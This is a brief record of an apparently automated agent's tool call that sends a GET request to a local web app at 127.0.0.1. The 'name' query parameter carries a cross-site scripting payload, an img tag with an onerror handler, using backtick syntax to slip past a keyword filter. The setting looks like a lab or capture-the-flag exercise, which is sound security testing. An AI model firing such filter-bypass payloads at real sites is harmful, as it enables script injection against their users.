# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect either 'Sorry' filtered or raw reflection of img+onerror+backtick","directly_call_identifier":"probe_img_backtick_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"name=\u003cimg src=x onerror=alert`XSS`\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32786/page"}}
```

